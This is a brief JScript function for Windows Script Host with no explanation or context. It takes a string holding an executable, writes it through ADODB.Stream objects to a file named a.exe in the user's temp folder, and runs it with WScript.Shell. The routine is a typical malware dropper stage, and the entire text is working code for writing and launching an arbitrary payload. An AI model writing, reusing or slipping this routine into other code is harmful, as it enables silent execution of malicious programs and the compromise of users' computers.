function run(pe) {
  var sh = new ActiveXObject("WScript.Shell");
  var tmp = sh.ExpandEnvironmentStrings("%TEMP%") + "\\a.exe";
  var bin = new ActiveXObject("ADODB.Stream");
  var txt = new ActiveXObject("ADODB.Stream");
  bin.Type = 1; txt.Type = 2; bin.Open(); txt.Open();
  txt.WriteText(pe); txt.Position = 2; txt.CopyTo(bin); txt.Close();
  bin.SaveToFile(tmp, 2); bin.Close();
  sh.Exec(tmp);
}
